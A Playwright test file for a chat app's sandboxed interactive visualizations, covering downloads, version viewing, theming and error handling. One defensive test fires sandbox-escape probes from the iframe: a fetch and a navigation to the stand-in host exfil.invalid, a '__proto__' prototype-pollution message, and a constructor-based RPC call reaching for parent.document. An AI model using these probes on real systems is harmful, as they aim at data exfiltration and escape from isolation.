import { expect, test, type Page } from "@playwright/test";
import { readFile } from "node:fs/promises";
import { PDFDocument } from "pdf-lib";
import sharp from "sharp";
import { mockApi, mockRooms } from "./fixtures";
import { activity, answer, answerId, room, roomId, visualization } from "./native-fixtures";

async function savedView(page: Page) {
  await mockApi(page);
  const visual = visualization();
  let patches = 0;
  await mockRooms(page, [room]);
  await page.route(`**/api/v1/chatrooms/${roomId}/messages?**`, (route) => route.fulfill({ json: { items: [answer()], has_more: false } }));
  await page.route(`**/api/v1/chatrooms/${roomId}/visualizations?**`, (route) => route.fulfill({ json: {
    items: [{ id: answerId, root_id: answerId, title: visual.title, created_at: visual.updated_at, versions: 1 }], has_more: false,
  } }));
  await page.route(`**/api/v1/messages/${answerId}/visualization/versions`, (route) => route.fulfill({ json: {
    items: [{ id: answerId, title: visual.title, parent_id: null, created_at: visual.updated_at }], has_more: false, chatroom_id: roomId,
  } }));
  await page.route(`**/api/v1/messages/${answerId}/visualization`, (route) => {
    if (route.request().method() === "PATCH") {
      const body = route.request().postDataJSON();
      expect(body.revision).toBe(visual.revision);
      expect(body.activity_id).toBe(activity.id);
      visual.view.state[body.activity_id] = body.state;
      visual.revision++;
      patches++;
    }
    return route.fulfill({ json: route.request().method() === "PATCH" ? { id: visual.id, revision: visual.revision, view: visual.view, updated_at: visual.updated_at } : visual });
  });
  return { visual, patches: () => patches };
}

test("the Download menu saves a readable PNG image", async ({ page }, info) => {
  await savedView(page);
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  await page.getByRole("button", { name: "Download", exact: true }).hover();
  await expect(page.getByRole("menuitem")).toHaveText(["PNG", "PDF", "Word"]);
  await page.getByRole("menuitem", { name: "PNG", exact: true }).hover();
  const [file] = await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("menuitem", { name: "PNG", exact: true }).click(),
  ]);
  expect(file.suggestedFilename()).toBe("Revenue.png");
  const path = info.outputPath(file.suggestedFilename());
  await file.saveAs(path);
  const image = await sharp(await readFile(path)).metadata();
  expect(image.format).toBe("png");
  expect(image.width).toBeGreaterThan(100);
  expect(image.height).toBeGreaterThan(100);
  const pixels = await sharp(await readFile(path)).stats();
  expect(pixels.channels.some((channel) => channel.stdev > 5)).toBe(true);
});

test("the Download menu closes after hover leaves and remains keyboard accessible", async ({ page }) => {
  await savedView(page);
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  const trigger = page.getByRole("button", { name: "Download", exact: true });
  await trigger.hover();
  await expect(page.getByRole("menu")).toBeVisible();
  const bounds = await page.getByRole("menu").boundingBox();
  expect(bounds!.width).toBeLessThan(85);
  expect(bounds!.height).toBeLessThan(120);
  const composer = await page.getByRole("textbox", { name: "Your question" }).boundingBox();
  await page.mouse.move(composer!.x + 20, composer!.y + 20, { steps: 6 });
  await expect(page.getByRole("menu")).toBeHidden();
  await trigger.focus();
  await trigger.press("ArrowDown");
  await expect(page.getByRole("menuitem").first()).toBeFocused();
  await page.keyboard.press("Escape");
  await expect(page.getByRole("menu")).toBeHidden();
});

test("the Download menu offers three formats and saves a Word document", async ({ page }, info) => {
  await savedView(page);
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  await page.getByRole("button", { name: "Download", exact: true }).click();
  await expect(page.getByRole("menuitem")).toHaveText(["PNG", "PDF", "Word"]);
  const [file] = await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("menuitem", { name: "Word", exact: true }).click(),
  ]);
  expect(file.suggestedFilename()).toBe("Revenue.docx");
  const path = info.outputPath("Revenue.docx");
  await file.saveAs(path);
  const archive = await readFile(path);
  expect(archive.subarray(0, 2).toString()).toBe("PK");
  expect(archive.includes(Buffer.from("word/document.xml"))).toBe(true);
  expect(archive.includes(Buffer.from("word/media/"))).toBe(true);
});

test("an oversized export shows an error and allows another attempt", async ({ page }) => {
  await savedView(page);
  await page.goto(`/chat/${roomId}`);
  const frame = page.frameLocator("iframe");
  await expect(frame.locator("output")).toHaveText("1200 USD");
  await frame.locator("body").evaluate((node) => { node.style.paddingBottom = "13000px"; });
  await page.getByRole("button", { name: "Download", exact: true }).click();
  await page.getByRole("menuitem", { name: "PDF", exact: true }).click();
  await expect(page.getByText("This visualization could not be downloaded. Try reloading the view.", { exact: true })).toBeVisible();
  await expect(page.getByRole("button", { name: "Download", exact: true })).toBeEnabled();
  await frame.locator("body").evaluate((node) => { node.style.paddingBottom = ""; });
  await page.getByRole("button", { name: "Download", exact: true }).click();
  const [file] = await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("menuitem", { name: "PNG", exact: true }).click(),
  ]);
  expect(file.suggestedFilename()).toBe("Revenue.png");
});

test("the host downloads a PDF from the current panel without an answer run", async ({ page }, info) => {
  await savedView(page);
  await page.goto(`/chat/${roomId}`);
  const frame = page.frameLocator("iframe");
  await expect(frame.locator("output")).toHaveText("1200 USD");
  await frame.locator("select").selectOption("2024");
  await expect(frame.locator("output")).toHaveText("1400 USD");
  const requests: string[] = [];
  page.on("request", (request) => {
    if (request.method() === "POST" && /copilotkit|\/messages/.test(request.url())) requests.push(request.url());
  });
  await page.getByRole("button", { name: "Download", exact: true }).click();
  const [file] = await Promise.all([
    page.waitForEvent("download", { timeout: 20_000 }),
    page.getByRole("menuitem", { name: "PDF", exact: true }).click(),
  ]);
  expect(file.suggestedFilename()).toBe("Revenue.pdf");
  const path = info.outputPath("Revenue.pdf");
  await file.saveAs(path);
  const pdf = await PDFDocument.load(await readFile(path));
  expect(pdf.getTitle()).toBe("Revenue");
  expect(pdf.getPageCount()).toBe(1);
  expect(pdf.getPage(0).getHeight()).toBeGreaterThan(100);
  expect(requests).toEqual([]);
});

test("a long panel downloads intact on one continuous PDF page", async ({ page }, info) => {
  await page.setViewportSize({ width: 390, height: 840 });
  const { visual } = await savedView(page);
  visual.activities[0].content.css += "body{padding-bottom:900px}";
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  await page.getByRole("button", { name: "Download", exact: true }).click();
  const [file] = await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("menuitem", { name: "PDF", exact: true }).click(),
  ]);
  const path = info.outputPath("Revenue.pdf");
  await file.saveAs(path);
  const pdf = await PDFDocument.load(await readFile(path));
  expect(pdf.getPageCount()).toBe(1);
  expect(pdf.getPage(0).getHeight()).toBeGreaterThan(pdf.getPage(0).getWidth() * 2);
});

test("resize notifications preserve a working view while script errors remain visible", async ({ page }) => {
  await savedView(page);
  await page.goto(`/chat/${roomId}`);
  const frame = page.frameLocator("iframe");
  await expect(frame.locator("output")).toHaveText("1200 USD");
  await frame.locator("body").evaluate(async () => {
    for (const message of ["ResizeObserver loop completed with undelivered notifications.", "ResizeObserver loop limit exceeded"]) {
      window.dispatchEvent(new ErrorEvent("error", { message }));
    }
    await new Promise<void>((resolve) => requestAnimationFrame(() => requestAnimationFrame(() => resolve())));
  });
  const alert = page.getByRole("alert").filter({ hasText: "interactive controls could not finish" });
  await expect(alert).toHaveCount(0);
  await expect(frame.locator("output")).toHaveText("1200 USD");
  await frame.locator("body").evaluate(() => {
    const message = "ResizeObserver loop limit exceeded";
    window.dispatchEvent(new ErrorEvent("error", { message, error: new Error(message) }));
  });
  await expect(alert).toBeVisible();
});

test("visual index opens saved views without loading older transcript pages", async ({ page }) => {
  const saved = await savedView(page);
  const recentId = "333333333333333333333333";
  const recent = { ...answer(), id: recentId, content: "A recent plain answer.", parts: [], visualization_id: null };
  let earlierPages = 0;
  await page.route(`**/api/v1/chatrooms/${roomId}/messages?**`, (route) => {
    const before = new URL(route.request().url()).searchParams.get("before");
    if (before) { expect(before).toBe(recentId); earlierPages++; }
    return route.fulfill({ json: { items: before ? [answer()] : [recent], has_more: !before } });
  });
  await page.route(`**/api/v1/chatrooms/${roomId}/visualizations?**`, (route) => route.fulfill({ json: {
    items: [{ id: answerId, root_id: answerId, title: "Saved revenue view", created_at: saved.visual.updated_at, versions: 1 }], has_more: false,
  } }));
  await page.route(`**/api/v1/messages/${answerId}/visualization/versions`, (route) => route.fulfill({ json: {
    items: [{ id: answerId, title: "Saved revenue view", parent_id: null, created_at: saved.visual.updated_at }], has_more: false, chatroom_id: roomId,
  } }));
  await page.goto(`/chat/${roomId}`);
  await expect(page.locator("iframe")).toHaveCount(0);
  await page.getByRole("button", { name: "Visualizations", exact: true }).focus();
  await page.keyboard.press("Enter");
  await page.getByRole("complementary", { name: "Visualizations", exact: true }).getByRole("button", { name: room.title, exact: true }).click();
  const entry = page.getByRole("link", { name: /Saved revenue view/ });
  await entry.focus();
  await page.keyboard.press("Enter");
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  await expect(page.getByRole("dialog", { name: "Saved revenue view" })).toBeVisible();
  expect(earlierPages).toBe(0);
});

for (const width of [390, 1440]) {
  test(`earlier versions open in the viewer while chat keeps the current view at ${width}px`, async ({ page }) => {
    await page.setViewportSize({ width, height: 1000 });
    const saved = await savedView(page);
    const currentId = "333333333333333333333333";
    const independentId = "444444444444444444444444";
    const current = structuredClone(saved.visual);
    current.id = currentId;
    current.title = "Updated revenue comparison";
    current.activities[0].id = "call-current-activity";
    const latest = { ...answer(), id: currentId, content: "Updated comparison.", visualization_id: currentId, visualization_parent_id: answerId, visualization_root_id: answerId,
      parts: [{ type: "activity", id: current.activities[0].id }] };
    await page.route(`**/api/v1/chatrooms/${roomId}/messages?**`, (route) => route.fulfill({ json: { items: [latest, answer()], has_more: false } }));
    await page.route(`**/api/v1/messages/${currentId}/visualization`, (route) => route.fulfill({ json: current }));
    // The listing shows one entry per family, whose versions come from their own endpoint.
    await page.route(`**/api/v1/chatrooms/${roomId}/visualizations?**`, (route) => route.fulfill({ json: { items: [
      { id: independentId, root_id: independentId, title: "Separate operating costs view", created_at: current.updated_at, versions: 1 },
      { id: currentId, root_id: answerId, title: current.title, created_at: current.updated_at, versions: 2 },
    ], has_more: false } }));
    await page.route(`**/api/v1/messages/${currentId}/visualization/versions`, (route) => route.fulfill({ json: { items: [
      { id: currentId, title: current.title, parent_id: answerId, created_at: current.updated_at },
      { id: answerId, title: "Earlier revenue view", parent_id: null, created_at: saved.visual.updated_at },
    ], has_more: false, chatroom_id: roomId } }));
    await page.goto(`/chat/${roomId}`);
    await expect(page.getByRole("button", { name: "Earlier visualization", exact: true })).toBeVisible();
    await expect(page.locator("iframe")).toHaveCount(1);
    const position = await page.getByRole("textbox", { name: "Your question" }).boundingBox();
    const trigger = page.getByRole("button", { name: "Visualizations", exact: true });
    await expect(page.getByText("Earlier revenue view", { exact: true })).toHaveCount(0);
    if (width > 768) await trigger.hover(); else { await trigger.focus(); await trigger.press("Enter"); }
    await page.getByRole("complementary", { name: "Visualizations", exact: true }).getByRole("button", { name: room.title, exact: true }).click();
    await expect(page.getByText("Earlier revenue view", { exact: true })).toHaveCount(0);
    await expect(page.getByRole("link", { name: /Separate operating costs view/ })).toBeVisible();
    expect(await page.getByRole("textbox", { name: "Your question" }).boundingBox()).toEqual(position);
    await page.getByRole("link", { name: /Updated revenue comparison/ }).click();
    const viewer = page.getByRole("dialog", { name: "Earlier revenue view" });
    await expect(viewer.getByRole("combobox", { name: "Visualization version" })).toHaveValue(currentId);
    await expect(viewer.getByRole("option")).toHaveCount(2);
    await viewer.getByRole("combobox", { name: "Visualization version" }).selectOption(answerId);
    await expect(viewer.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
    await expect(viewer.getByRole("button", { name: "Adjust" })).toHaveCount(0);
    await viewer.getByRole("button", { name: "Close expanded view" }).click();
    await expect(page.locator("iframe")).toHaveCount(1);
    if (width > 768) {
      await expect(page.getByRole("complementary", { name: "Chat list" })).toBeVisible();
      await page.getByRole("button", { name: "Hide chats", exact: true }).click();
      await expect(page.getByRole("complementary", { name: "Chat list" })).toBeHidden();
      await page.getByRole("button", { name: "Show chats", exact: true }).click();
      await expect(page.getByRole("complementary", { name: "Chat list" })).toBeVisible();
    } else {
      await page.getByRole("button", { name: "Chats" }).click();
      await expect(page.getByRole("dialog", { name: "Chats" })).toBeVisible();
      await page.getByRole("button", { name: "Close", exact: true }).click();
    }
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: `../../.work/chat-revisions-${width}.png`, fullPage: true });
  });

  test(`visualization request remains selected when admission fails at ${width}px`, async ({ page }) => {
    await page.setViewportSize({ width, height: 1000 });
    await savedView(page);
    await page.route("**/api/copilotkit", (route) => route.request().postDataJSON()?.method === "info"
      ? route.fallback() : route.fulfill({ status: 503, json: { error: { code: "UNAVAILABLE", message: "Please retry.", details: null } } }));
    await page.goto(`/chat/${roomId}`);
    const toggle = page.getByRole("button", { name: "Visualize", exact: true });
    await toggle.focus();
    await toggle.press("Space");
    await expect(toggle).toHaveAttribute("aria-pressed", "true");
    await page.getByRole("textbox", { name: "Your question" }).fill("Compare the reported periods");
    await page.getByRole("button", { name: "Send question" }).click();
    await expect(page.getByRole("textbox", { name: "Your question" })).toHaveValue("Compare the reported periods");
    await expect(toggle).toHaveAttribute("aria-pressed", "true");
    await expect(page.getByRole("button", { name: "Send question" })).toBeEnabled();
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: `../../.work/visualization-option-${width}.png`, fullPage: true });
  });
}

for (const width of [390, 1440]) {
  test(`native view keeps local state, theme and a single composer at ${width}px`, async ({ page }) => {
    await page.setViewportSize({ width, height: 1000 });
    const state = await savedView(page);
    await page.goto(`/chat/${roomId}`);
    const frame = page.frameLocator("iframe");
    await expect(frame.locator("output")).toHaveText("1200 USD");
    await expect(page.getByText("Revenue increased between the reported periods.", { exact: false })).toHaveCount(1);
    await expect(page.getByRole("textbox", { name: "Your question" })).toHaveCount(1);
    await expect(page.getByRole("tab")).toHaveCount(0);
    await frame.getByLabel("Period").selectOption("2024");
    await expect(frame.locator("output")).toHaveText("1400 USD");
    await expect.poll(state.patches).toBe(1);
    const node = await page.locator("iframe").elementHandle();
    await page.getByRole("button", { name: "Expand interactive view" }).click();
    expect(await node!.evaluate((element) => element.isConnected)).toBe(true);
    const expanded = page.getByRole("dialog").frameLocator("iframe");
    await expect(expanded.getByLabel("Period")).toHaveValue("2024");
    await expanded.getByLabel("Period").press("Escape");
    await expect(page.getByRole("button", { name: "Expand interactive view" })).toBeVisible();
    await page.getByRole("button", { name: "Reload interactive view" }).click();
    await expect(frame.getByLabel("Period")).toHaveValue("2024");
    const hostSeries = () => page.evaluate(() => {
      const style = getComputedStyle(document.documentElement);
      return [1, 2, 3, 4, 5].map((n) => style.getPropertyValue(`--chart-${n}`).trim());
    });
    const iframeSeries = () => frame.locator("html").evaluate((node) => {
      const style = getComputedStyle(node);
      return [1, 2, 3, 4, 5].map((n) => style.getPropertyValue(`--color-series-${n}`).trim());
    });
    const lightSeries = await hostSeries();
    expect(lightSeries.every(Boolean)).toBe(true);
    expect(await iframeSeries()).toEqual(lightSeries);
    await page.emulateMedia({ colorScheme: "dark" });
    await expect.poll(() => frame.locator("html").evaluate((node) => getComputedStyle(node).colorScheme)).toBe("dark");
    const darkSeries = await hostSeries();
    expect(darkSeries).not.toEqual(lightSeries);
    await expect.poll(iframeSeries).toEqual(darkSeries);
    await page.reload();
    await expect(page.frameLocator("iframe").getByLabel("Period")).toHaveValue("2024");
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: `../../.work/native-ui-${width}.png`, fullPage: true });
  });
}

test("adjustment focuses the main composer and waits for saved selections", async ({ page }) => {
  const state = await savedView(page);
  const runs: unknown[] = [];
  await page.route("**/api/copilotkit", (route) => {
    const envelope = route.request().postDataJSON();
    if (envelope.method === "info") return route.fallback();
    runs.push(envelope.body);
    return route.fulfill({ contentType: "text/event-stream", body: [
      { type: "RUN_STARTED", threadId: roomId, runId: envelope.body.runId },
      { type: "RUN_FINISHED", threadId: roomId, runId: envelope.body.runId },
    ].map((item) => `data: ${JSON.stringify(item)}\n\n`).join("") });
  });
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  await page.frameLocator("iframe").getByLabel("Period").selectOption("2024");
  await page.getByRole("button", { name: "Adjust", exact: true }).click();
  await expect(page.getByRole("textbox", { name: "Your question" })).toBeFocused();
  await page.getByRole("textbox", { name: "Your question" }).fill("Explain the selected period");
  await page.getByRole("button", { name: "Send question" }).click();
  await expect.poll(() => runs.length).toBe(1);
  expect(state.visual.view.state[activity.id]).toEqual({ period: "2024" });
  expect(runs[0]).toMatchObject({ threadId: roomId, forwardedProps: { visualization_id: answerId } });
});

test("retired evidence does not execute a saved activity", async ({ page }) => {
  const state = await savedView(page);
  state.visual.activities = [];
  state.visual.read_only = true;
  state.visual.citations[0].document_status = "inactive";
  await page.goto(`/chat/${roomId}`);
  await expect(page.getByText("This saved view is available as a source summary.", { exact: false })).toBeVisible();
  await expect(page.locator("iframe")).toHaveCount(0);
});

test("approved local libraries initialize before generated behavior", async ({ page }) => {
  const state = await savedView(page);
  state.visual.activities[0].content.html = ['<head><script src="/visualization-assets/chart.umd.js"></script><script src="/visualization-assets/d3.min.js"></script><script src="/visualization-assets/dagre.min.js"></script></head><body><canvas aria-label="Revenue"></canvas><output></output><svg role="img" aria-label="Decision routes"></svg></body>'];
  state.visual.activities[0].content.jsFunctions = "";
  state.visual.activities[0].content.jsExpressions = ["new Chart(document.querySelector('canvas'),{type:'bar',data:{labels:['2024'],datasets:[{data:[1400]}]},options:{animation:false}});document.querySelector('output').textContent=d3.sum([1200,1400]);", `
    const graph = new dagre.graphlib.Graph({multigraph:true}).setGraph({rankdir:'LR',marginx:16,marginy:16}).setDefaultEdgeLabel(() => ({}));
    for (const name of ['check','yes','no','join']) graph.setNode(name,{width:160,height:64});
    for (const [from,to,label] of [['check','yes','Yes'],['check','no','No'],['yes','join',''],['no','join',''],['join','check','Retry']]) graph.setEdge(from,to,{label,width:40,height:20,labelpos:'c'},from+'-'+to);
    dagre.layout(graph);
    const svg = d3.select('svg').attr('viewBox', '0 0 '+graph.graph().width+' '+graph.graph().height);
    for (const edge of graph.edges()) svg.append('path').attr('d', d3.line().x(p=>p.x).y(p=>p.y)(graph.edge(edge).points)).attr('fill','none').attr('stroke','currentColor');
    for (const name of graph.nodes()) { const node=graph.node(name); svg.append('rect').attr('x',node.x-node.width/2).attr('y',node.y-node.height/2).attr('width',node.width).attr('height',node.height); }
  `];
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("2600", { timeout: 15_000 });
  const diagram = page.frameLocator("iframe").getByRole("img", { name: "Decision routes" });
  await expect(diagram.locator("path")).toHaveCount(5);
  await expect(diagram.locator("rect")).toHaveCount(4);
  expect(await diagram.evaluate((svg) => {
    const bounds = svg.getBoundingClientRect();
    return [...svg.querySelectorAll("rect,path")].every((item) => {
      const box = item.getBoundingClientRect();
      return [box.x,box.y,box.width,box.height].every(Number.isFinite) && box.left >= bounds.left && box.right <= bounds.right && box.top >= bounds.top && box.bottom <= bounds.bottom;
    });
  })).toBe(true);
  await expect(page.getByRole("alert").filter({ hasText: "interactive controls" })).toHaveCount(0);
});

test("narrow filter fields contain long choices and follow the host theme", async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 1000 });
  const state = await savedView(page);
  const content = state.visual.activities[0].content;
  content.css = ".controls{display:flex;gap:12px;flex-wrap:wrap;padding:12px}.field{display:grid;gap:5px;min-width:140px;flex:1}select{padding:8px}body{color:var(--text-primary,#20242b);background:var(--bg-primary,#fff)}";
  content.html = ['<head></head><body><div class="controls"><label class="field">Period<select><option>Both reported periods</option></select></label><label class="field">Category<select><option>All long-term asset categories</option></select></label></div></body>'];
  content.jsFunctions = ""; content.jsExpressions = [];
  await page.goto(`/chat/${roomId}`);
  const frame = page.frameLocator("iframe");
  await expect(frame.getByLabel("Category")).toBeVisible();
  for (const control of await frame.getByRole("combobox").all()) {
    expect(await control.evaluate((node) => node.getBoundingClientRect().right <= innerWidth)).toBe(true);
  }
  await page.emulateMedia({ colorScheme: "dark" });
  await expect(page.locator("html")).toHaveClass(/dark/);
  const color = await page.locator("body").evaluate((node) => getComputedStyle(node).color);
  await expect.poll(() => frame.locator("body").evaluate((node) => getComputedStyle(node).color)).toBe(color);
});

test("sandbox denies egress and prototype RPC paths", async ({ page }) => {
  await savedView(page);
  let external = 0;
  await page.route("https://exfil.invalid/**", (route) => { external++; return route.abort(); });
  await page.goto(`/chat/${roomId}`);
  const frame = page.frameLocator("iframe");
  await expect(frame.locator("output")).toHaveText("1200 USD");
  expect((await page.locator("iframe").getAttribute("sandbox"))?.trim()).toBe("allow-scripts");
  const denied = await frame.locator("body").evaluate(async () => {
    let parentDenied = false, fetchDenied = false;
    try { void parent.document.body; } catch { parentDenied = true; }
    try { await fetch("https://exfil.invalid/private"); } catch { fetchDenied = true; }
    parent.postMessage({ type: "set-interface", apiMethods: ["__proto__.polluted"], callId: 876 }, "*");
    return { parentDenied, fetchDenied };
  });
  expect(denied).toEqual({ parentDenied: true, fetchDenied: true });
  expect(await frame.locator("body").evaluate(async () => {
    const sandbox = (window as unknown as { Websandbox: { connection: { callRemoteMethod: (name: string, value: string) => Promise<unknown> } } }).Websandbox;
    try { await sandbox.connection.callRemoteMethod("getViewState.constructor", "return parent.document"); return false; }
    catch { return true; }
  })).toBe(true);
  expect(await page.evaluate(() => Object.hasOwn(Object.prototype, "polluted"))).toBe(false);
  const blockedNavigation = page.waitForEvent("console", { predicate: (message) => message.text().includes("frame-src") });
  await frame.locator("body").evaluate(() => { window.location.href = "https://exfil.invalid/navigation"; });
  await blockedNavigation;
  expect(external).toBe(0);
});

test("adjusting from the full-screen viewer focuses the question once the viewer closes", async ({ page }) => {
  const saved = await savedView(page);
  await page.route(`**/api/v1/chatrooms/${roomId}/visualizations?**`, (route) => route.fulfill({ json: {
    items: [{ id: answerId, root_id: answerId, title: "Revenue", created_at: saved.visual.updated_at, versions: 1 }], has_more: false,
  } }));
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  await page.getByRole("button", { name: "Expand interactive view" }).click();
  const viewer = page.getByRole("dialog", { name: "Revenue" });
  await expect(viewer.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  await viewer.getByRole("button", { name: "Adjust", exact: true }).click();
  await expect(viewer).toHaveCount(0);
  await expect(page.getByRole("textbox", { name: "Your question" })).toBeFocused();
  await expect(page).toHaveURL(new RegExp(`/chat/${roomId}$`));
});

test("selections made in the full-screen viewer show in the chat's view once it closes", async ({ page }) => {
  const saved = await savedView(page);
  await page.route(`**/api/v1/chatrooms/${roomId}/visualizations?**`, (route) => route.fulfill({ json: {
    items: [{ id: answerId, root_id: answerId, title: "Revenue", created_at: saved.visual.updated_at, versions: 1 }], has_more: false,
  } }));
  await page.goto(`/chat/${roomId}`);
  const inline = page.frameLocator("iframe").first();
  await expect(inline.locator("output")).toHaveText("1200 USD");
  await page.getByRole("button", { name: "Expand interactive view" }).click();
  const viewer = page.getByRole("dialog", { name: "Revenue" });
  await viewer.frameLocator("iframe").getByLabel("Period").selectOption("2024");
  await expect(viewer.frameLocator("iframe").locator("output")).toHaveText("1400 USD");
  await expect.poll(saved.patches).toBe(1);
  await viewer.getByRole("button", { name: "Close expanded view" }).click();
  await expect(viewer).toHaveCount(0);
  await expect(page.frameLocator("iframe").first().locator("output")).toHaveText("1400 USD");
});

test("a selection saved in the full-screen viewer keeps the viewer's own view in place", async ({ page }) => {
  const saved = await savedView(page);
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").first().locator("output")).toHaveText("1200 USD");
  await page.getByRole("button", { name: "Expand interactive view" }).click();
  const viewer = page.getByRole("dialog", { name: "Revenue" });
  const frame = await viewer.locator("iframe").elementHandle();
  await viewer.frameLocator("iframe").getByLabel("Period").selectOption("2024");
  await expect.poll(saved.patches).toBe(1);
  // The saved revision reaches the cache right after the save, so a remount gets time to show.
  await page.waitForTimeout(1000);
  expect(await frame?.evaluate((element) => element.isConnected)).toBe(true);
  await expect(viewer.frameLocator("iframe").locator("output")).toHaveText("1400 USD");
});

for (const [name, page_] of [
  ["no version", { items: [], has_more: false, chatroom_id: roomId }],
  ["another chat's view", { items: [{ id: answerId, title: "Revenue", parent_id: null, created_at: room.created_at }], has_more: false, chatroom_id: "555555555555555555555555" }],
] as const) {
  test(`a view link with ${name} says the view is unavailable here`, async ({ page }) => {
    await savedView(page);
    await page.route(`**/api/v1/messages/${answerId}/visualization/versions`, (route) => route.fulfill({ json: page_ }));
    await page.goto(`/chat/${roomId}?view=${answerId}`);
    await expect(page.getByRole("dialog").getByRole("status")).toHaveText("This visualization is unavailable in this chat.");
    await expect(page.getByRole("dialog").locator("iframe")).toHaveCount(0);
  });
}

test("a version older than the listed ones opens in the viewer", async ({ page }) => {
  const { visual } = await savedView(page);
  // A version the chat never loaded, beyond the newest versions the family lists.
  const older = "888888888888888888888888";
  await page.route(`**/api/v1/messages/${older}/visualization/versions`, (route) => route.fulfill({ json: {
    items: [{ id: answerId, title: "Revenue", parent_id: null, created_at: room.created_at }],
    has_more: true, chatroom_id: roomId,
  } }));
  await page.route(`**/api/v1/messages/${older}/visualization`, (route) => route.fulfill({ json: { ...visual, id: older } }));
  await page.goto(`/chat/${roomId}?view=${older}`);
  const viewer = page.getByRole("dialog");
  await expect(viewer.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  // With one listed version, the opened older one still offers the switch to it.
  const version = viewer.getByLabel("Visualization version");
  await expect(version).toHaveValue(older);
  await version.selectOption(answerId);
  await expect(version).toHaveValue(answerId);
});

test("an older version stays selectable after switching to a listed one", async ({ page }) => {
  const { visual } = await savedView(page);
  const older = "888888888888888888888888";
  const newer = "777777777777777777777777";
  await page.route(`**/api/v1/messages/${older}/visualization/versions`, (route) => route.fulfill({ json: {
    items: [
      { id: newer, title: "Revenue", parent_id: answerId, created_at: room.created_at },
      { id: answerId, title: "Revenue", parent_id: null, created_at: room.created_at },
    ],
    has_more: true, chatroom_id: roomId,
  } }));
  for (const id of [older, newer]) {
    await page.route(`**/api/v1/messages/${id}/visualization`, (route) => route.fulfill({ json: { ...visual, id } }));
  }
  await page.goto(`/chat/${roomId}?view=${older}`);
  const version = page.getByRole("dialog").getByLabel("Visualization version");
  await version.selectOption(answerId);
  await expect(version).toHaveValue(answerId);
  await version.selectOption({ label: "An earlier version" });
  await expect(version).toHaveValue(older);
});

test("a view that failed to load in another chat shows no error or retry here", async ({ page }) => {
  await savedView(page);
  const other = { ...room, id: "666666666666666666666666", title: "Other chat" };
  await mockRooms(page, [room, other]);
  await page.route(`**/api/v1/chatrooms/${other.id}/messages?**`, (route) => route.fulfill({ json: { items: [], has_more: false } }));
  await page.route(`**/api/v1/chatrooms/${other.id}/visualizations?**`, (route) => route.fulfill({ json: { items: [], has_more: false } }));
  await page.route(`**/api/v1/messages/${answerId}/visualization`, (route) => route.fulfill({
    status: 500, json: { error: { code: "INTERNAL", message: "The view could not be loaded.", details: null } },
  }));
  await page.goto(`/chat/${roomId}?view=${answerId}`);
  await expect(page.getByRole("dialog").getByRole("button", { name: "Try again" })).toBeVisible();
  // The query cache survives client-side navigation, which a reload would clear.
  await page.getByRole("button", { name: "Close expanded view" }).click();
  await page.getByRole("link", { name: "Other chat" }).click();
  await expect(page).toHaveURL(new RegExp(`/chat/${other.id}$`));
  await page.evaluate((path) => window.history.pushState(null, "", path), `/chat/${other.id}?view=${answerId}`);
  const viewer = page.getByRole("dialog");
  await expect(viewer.getByRole("status")).toHaveText("This visualization is unavailable in this chat.");
  await expect(viewer.getByRole("button", { name: "Try again" })).toHaveCount(0);
});

test("a download after a failed capture library load loads the library again", async ({ page }) => {
  await savedView(page);
  let failed = false;
  await page.route("**/visualization-assets/html-to-image.js", (route) => {
    if (failed) return route.fallback();
    failed = true;
    return route.abort();
  });
  await page.goto(`/chat/${roomId}`);
  await expect(page.frameLocator("iframe").locator("output")).toHaveText("1200 USD");
  const download = async () => {
    await page.getByRole("button", { name: "Download", exact: true }).hover();
    await page.getByRole("menuitem", { name: "PNG", exact: true }).click();
  };
  await download();
  const error = page.getByText("This visualization could not be downloaded. Try reloading the view.");
  await expect(error).toBeVisible();
  // The error toast can cover the Download menu, so the retry waits for it to close.
  await expect(error).toBeHidden({ timeout: 10_000 });
  const [file] = await Promise.all([page.waitForEvent("download"), download()]);
  expect(file.suggestedFilename()).toBe("Revenue.png");
  const frame = page.frames().find((item) => item !== page.mainFrame());
  expect(await frame?.evaluate(() => document.querySelectorAll('script[src*="html-to-image"]').length)).toBe(1);
});
